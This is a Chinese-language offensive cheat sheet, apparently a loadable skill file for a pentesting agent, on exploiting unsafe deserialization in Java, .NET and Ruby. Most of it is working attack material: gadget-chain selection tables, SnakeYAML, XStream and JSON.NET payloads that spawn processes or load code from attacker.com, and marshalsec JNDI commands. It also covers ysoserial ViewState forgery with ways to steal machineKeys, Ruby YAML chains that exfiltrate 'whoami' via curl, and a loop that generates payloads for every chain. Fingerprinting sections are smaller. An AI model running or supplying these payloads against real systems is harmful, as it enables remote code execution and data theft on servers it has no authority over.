# Java Gadget 链与跨语言反序列化深入

> **加载判据**：需 Java gadget 链版本兼容性、SnakeYAML/Hessian/Kryo 模式、.NET ViewState 伪造、Ruby YAML 利用或 magic bytes 指纹时加载。

## 1. JAVA GADGET 链版本兼容性矩阵
格式：`链 | 依赖 | 版本 | JDK 约束 | 执行类型`。

### 1.1 CommonsCollections 链
```
CC1 | CC 3.x | 3.0–3.2.1 | JDK<8u72 | Runtime.exec()
CC2 | CC 4.x | 4.0 | 无(TemplatesImpl) | 字节码执行
CC3 | CC 3.x | 3.0–3.2.1 | JDK<8u72 | TemplatesImpl
CC4 | CC 4.x | 4.0 | 无 | TemplatesImpl
CC5 | CC 3.x | 3.0–3.2.1 | JDK≥8 可用 | TiedMapEntry→Runtime.exec()
CC6 | CC 3.x | 3.1–3.2.1 | 所有 | HashSet→Runtime.exec()
CC7 | CC 3.x | 3.1–3.2.1 | 所有 | Hashtable→Runtime.exec()
```
推荐优先级：CC6 → CC7 → CC5（兼容性最广，不受 JDK 限制）。

### 1.2 CommonsBeanutils 链
```
CB1 | BU 1.x + CC 3.x | BU 1.6.1–1.9.4, CC≤3.2.1 | PropertyUtils.getProperty→TemplatesImpl
CB1(无 CC) | 仅 BU 1.x | BU 1.8.3–1.9.4 | 需 commons-logging；不依赖 CC
```

### 1.3 Spring Framework 链
```
Spring1 | Spring Core + Beans | 已知 4.1.4 | MethodInvokeTypeProvider→TemplatesImpl
Spring2 | Spring Core | 4.1.4 | ObjectFactoryDelegatingInvocationHandler
```

### 1.4 纯 JDK 链（无外部依赖）
```
Jdk7u21 | 7u21 | AnnotationInvocationHandler + TemplatesImpl；7u25 已修补
JRMPClient | 全部 | 触发向攻击者 RMI 服务器的 JRMP 调用（可串联）
JRMPListener | 全部 | 在受害者上开 RMI 监听
URLDNS | 全部 | 仅 DNS，确认探测用，不 RCE
```

### 1.5 其他值得注意的链
```
Groovy1 | Groovy 1.7–2.4 | MethodClosure + ConvertedClosure
Hibernate1 | Hibernate 5.x(javassist/cglib) | BasicLazyInitializer→TemplatesImpl
Hibernate2 | Hibernate 5.x | AbstractComponentTuplizer
JBossInterceptors1 | JBoss Interceptors + weld-core | 现代应用少见
Myfaces1 | MyFaces 1.x | ViewState 反序列化
Myfaces2 | MyFaces 2.x | ViewState 反序列化
ROME | ROME 1.0 | ObjectBean→EqualsBean→ToStringBean
Vaadin1 | Vaadin | PropertysetItem 链
Wicket1 | Apache Wicket | 需特定 classpath
C3P0 | C3P0 | PoolBackedDataSource→JNDI/URL 类加载
Clojure | Clojure | core$fn→任意函数执行
BeanShell1 | BeanShell 2.x | XThis + Interpreter.eval()
Jython1 | Jython | PyFunction→JVM 执行任意 Python
MozillaRhino1/2 | Rhino JS 引擎 | NativeJavaObject 链
```

### 1.6 链选择决策树
```
识别依赖库（错误消息、pom.xml、MANIFEST.MF）：
├─ CC 3.x？ ├ JDK<8u72→CC1、CC3 └ JDK≥8u72→CC5、CC6、CC7
├─ CC 4.x？ → CC2、CC4
├─ Commons BeanUtils？ → CB1（无论有无 CC）
├─ Spring？ → Spring1、Spring2
├─ Groovy？ → Groovy1
├─ Hibernate+javassist/cglib？ → Hibernate1、Hibernate2
├─ 无外部依赖？ ├ 先试 URLDNS ├ JDK 7u21→Jdk7u21 └ JRMPClient→串联 RMI 服务器
└─ 未知？依次 CC6、CB1、URLDNS
```

## 2. SnakeYAML 利用链
`!!` 标签构造任意 Java 对象；`Yaml.load()` 未用 `SafeConstructor` 时实例化任意类。

### 2.1 ScriptEngineManager / URLClassLoader
```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/exploit.jar"]
  ]]
]
```
流程：URLClassLoader 指向攻击者 JAR → ScriptEngineManager → ServiceLoader 加载 `META-INF/services/javax.script.ScriptEngineFactory` → 恶意实现 → RCE。JAR：`exploit.jar/META-INF/services/javax.script.ScriptEngineFactory → "Exploit"` + `Exploit.class`（静态块执行命令）。

### 2.2 基于 SPI 的变体
```yaml
# ProcessBuilder（Java 9+）
!!sun.misc.Service [ !!java.lang.ProcessBuilder [["curl", "http://attacker.com/pwned"]] ]
# URLClassLoader 形式
!!java.beans.XMLDecoder <java>
  <object class="java.lang.Runtime" method="getRuntime">
    <void method="exec"><string>calc</string></void>
  </object>
</java>
```

### 2.3 检测与探测
```
迹象：Content-Type application/x-yaml / text/yaml；POST/上传/配置端点含 !! 标签；Spring Cloud Config Server
# DNS 探测：
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://UNIQUE.YOUR-OOB-DOMAIN.interactsh.com/probe"]
  ]]
]
```

## 3. HESSIAN / KRYO / AVRO 反序列化

### 3.1 Hessian
`HessianInput.readObject()` 可反序列化任意 Java 对象。
```
# 指纹：Content-Type x-application/hessian / application/x-hessian；二进制以 'c'(call)、'H'(2.0)、'r'(reply) 开头
# URL：/hessian、/remoting/*、/service/*；脆弱配置：Spring Remoting、Resin、Dubbo RPC
```
```bash
java -cp marshalsec.jar marshalsec.Hessian \
  SpringPartiallyComparableAdvisorHolder "ldap://attacker.com:1389/Exploit"
java -cp marshalsec.jar marshalsec.Hessian2 \
  SpringAbstractBeanFactoryPointcutAdvisor "ldap://attacker.com:1389/Exploit"
```
常见 gadget：`SpringPartiallyComparableAdvisorHolder`/`SpringAbstractBeanFactoryPointcutAdvisor` → JNDI；`Rome` → `EqualsBean` → `ToStringBean` → JNDI/`TemplatesImpl`；`Resin` → `QName` → 类加载。

### 3.2 Kryo
```
# 指纹：二进制无标准 magic bytes；多见于消息队列(Kafka/RabbitMQ)
# kryo.setRegistrationRequired(false) → 任意类可反序列化，用标准 Java gadget
# 要求注册但允许危险类：查 java.net.URL、javax.management.*、java.lang.ProcessBuilder
```

### 3.3 Apache Avro
```
# 指纹：Content-Type avro/binary、application/avro；schema registry；结构由 schema 定义
# 通常更安全，但满足以下条件时反射 API 可滥用：
# schema 指定 "java-class" / 注册自定义反序列化器 / GenericDatumReader 配合 ReflectDatumReader
```

### 3.4 XStream
```
# 指纹：含 <sorted-set>、<dynamic-proxy>、<tree-map> 的 XML；常见于 Jenkins/Bamboo/TeamCity
# 载荷（1.4.7 之前）：
<sorted-set>
  <string>foo</string>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder"><command><string>calc</string></command></target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</sorted-set>
# marshalsec：java -cp marshalsec.jar marshalsec.XStream ImageIO "calc"
```

## 4. .NET VIEWSTATE 反序列化

### 4.1 结构与 machineKey
```
<input type="hidden" name="__VIEWSTATE" value="BASE64_ENCODED_DATA" />
结构（base64 解码）：序列化对象图(LosFormatter→ObjectStateFormatter→BinaryFormatter)；可选 MAC(HMAC-SHA1/SHA256)；可选加密(AES)
<machineKey validationKey="HEXKEY_FOR_MAC" decryptionKey="HEXKEY_FOR_ENCRYPTION" validation="SHA1" decryption="AES" />
```
获取 machineKey：1) LFI 读 `web.config`；2) 信息泄露（错误页/调试端点）；3) 已知默认密钥（SharePoint、DotNetNuke）；4) `.config` 备份；5) Azure `WEBSITE_AUTH_ENCRYPTION_KEY` 环境变量。

### 4.2 ViewState 伪造
```bash
# 已知 machineKey
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "powershell -enc BASE64_PAYLOAD" --path="/target-page.aspx" --apppath="/" \
  --decryptionalg="AES" --decryptionkey="DECRYPTION_KEY_HEX" \
  --validationalg="SHA1" --validationkey="VALIDATION_KEY_HEX" --islegacy
# 无加密（enableViewStateMac=false 或较老 .NET）
ysoserial.exe -p ViewState -g TypeConfuseDelegate \
  -c "cmd /c whoami > C:\out.txt" --validationalg="SHA1" --validationkey="VALIDATION_KEY_HEX"
```

### 4.3 无 machineKey
```
# .NET < 4.5 且 enableViewStateMac="false"：无 MAC → 直接构造
Blacklist3r.exe --viewstate "BASE64_VIEWSTATE" --path "/page.aspx" --apppath "/"
# __VIEWSTATEGENERATOR：隐藏字段 8 个十六进制字符，有助密钥派生
```

### 4.4 JSON.NET TypeNameHandling
```json
// 脆弱配置：JsonConvert.DeserializeObject<T>(json, new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All });  // 或 Auto、Objects、Arrays
// ObjectDataProvider 链：
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd.exe", "/c calc"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
  }
}
// 替代：AssemblyInstaller 从攻击者路径加载程序集
{"$type": "System.Configuration.Install.AssemblyInstaller, System.Configuration.Install", "Path": "\\\\attacker.com\\share\\payload.dll"}
```

## 5. RUBY YAML.load 与 YAML.safe_load
`YAML.load` 通过 `!ruby/object:` 标签构造任意对象，等同 `Marshal.load` / Java `readObject()`。

### 5.1 Ruby ≤ 2.7.2 — Gem::Requirement 链
```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  specs:
    - !ruby/object:Gem::Source
      current_fetch_uri: !ruby/object:URI::Generic
        path: "| curl http://attacker.com/pwned"
```

### 5.2 Ruby 2.x–3.x — Gem::Installer 链
```yaml
--- !ruby/hash:Gem::Installer
i: x
--- !ruby/hash:Gem::SpecFetcher
i: y
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
      read: 0
      header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
      socket: &1 !ruby/object:Gem::RequestSet
        sets: !ruby/object:Net::WriteAdapter
          socket: !ruby/module 'Kernel'
          method_id: :system
        git_set: "curl http://attacker.com/$(whoami)"
      method_id: :resolve
```

### 5.3 检测与 Psych 版本
```ruby
# 脆弱：YAML.load(user_input) / YAML.load(File.read(user_controlled_path)) / YAML.load(params[:config])
# 安全：YAML.safe_load(input) / YAML.safe_load(input, permitted_classes: [Symbol, Date]) / Psych.safe_load(input)
```
```
Ruby | Psych | YAML.load 行为
≤2.0 | 2.x | 可构造任意对象
2.1–2.7 | 3.x | 任意对象（2.6+ 弃用警告）
3.0 | 3.3 | 警告但仍工作
3.1+ | 4.0 | 默认等同 safe_load；需改用 unsafe_load
```

## 6. 检测指纹 — MAGIC BYTES

### 6.1 按格式
```
Hex | Base64 | 格式(语言)
AC ED 00 05 | rO0AB | Java 序列化对象(Java)
00 01 00 00 00 FF FF FF FF | AAEAAAD///// | .NET BinaryFormatter(.NET)
FF 01 | /w | .NET ObjectStateFormatter/.NET
80 02/03/04/05 | 不一 | Python pickle(2/3/4/5)
89 50 4E 47 | iVBOR | PNG 藏 phar(PHP)
4F 3A | Tz | PHP 序列化对象 O:N:"Class"
61 3A | YT | PHP 序列化数组 a:N:{
04 08 | 不一 | Ruby Marshal
1F 8B | H4s | Gzip 包裹序列化数据
48 02 或 63 | 不一 | Hessian(Java)
```

### 6.2 Content-Type
```
application/x-java-serialized-object | ObjectOutputStream | 严重
application/x-java-serialized-object-xml | XMLEncoder/XMLDecoder | 严重
x-application/hessian / application/x-hessian | Hessian | 严重
application/x-amf | AMF(常包裹 Java) | 高
application/x-yaml / text/yaml | YAML(查 !! 标签) | 高(YAML.load)
application/java-archive | JAR | 视上下文
application/x-protobuf | Protobuf(通常安全) | 低
含 $type 的 application/json | JSON.NET TypeNameHandling | 严重
含可疑元素的 application/xml | XStream/XMLDecoder | 严重
```

### 6.3 按 Cookie/参数名
```
rememberMe | Java 序列化+AES | Shiro
__VIEWSTATE | .NET ObjectStateFormatter | ASP.NET WebForms
__EVENTTARGET | .NET(与 ViewState 关联) | ASP.NET WebForms
JSESSIONID + 二进制 cookie | Java 序列化 | Java 服务器
rack.session | Ruby Marshal(base64) | Rails/Rack
_session_id + 二进制 | Python pickle/JSON | Django/Flask
connect.sid | Node.js 会话(通常 JSON) | Express
ci_session | PHP 序列化 | CodeIgniter
PHPSESSID + 序列化数据 | PHP 序列化 | PHP
```

### 6.4 快速识别
```bash
echo "BASE64_DATA" | base64 -d | xxd | head -1
# Java: ac ed 00 05 ; .NET: 00 01 00 00 00 ff ff ff ff
# Python pickle: 80 0N(N=版本) ; PHP: O: 或 a: 前缀
```

## 7. 工具快速参考
```
ysoserial(Java) gadget 链载荷生成
ysoserial.net(.NET) .NET gadget 链载荷生成
marshalsec(Java) Hessian、XStream、JNDI 等格式载荷
PHPGGC(PHP) PHP gadget 链(Laravel、Symfony 等)
pimpmykali/ysoserial-modified(Java) 扩展版 ysoserial
GadgetInspector(Java) classpath 自动发现 gadget 链
Blacklist3r(.NET) ViewState 密钥测试与伪造
SerializationDumper(Java) 解码检查 Java 序列化对象
jdeserialize(Java) 解析 Java 序列化流
```
```bash
# ysoserial —— DNS 回调批量尝试所有链
for chain in CommonsCollections1 CommonsCollections2 CommonsCollections3 \
  CommonsCollections4 CommonsCollections5 CommonsCollections6 \
  CommonsCollections7 CommonsBeanutils1 Spring1 Spring2 \
  Groovy1 Hibernate1 Jdk7u21 URLDNS; do
  java -jar ysoserial.jar $chain "http://${chain}.TOKEN.collab.net" 2>/dev/null | \
    base64 -w0 > "${chain}.b64"
  echo "已生成：${chain}"
done
```
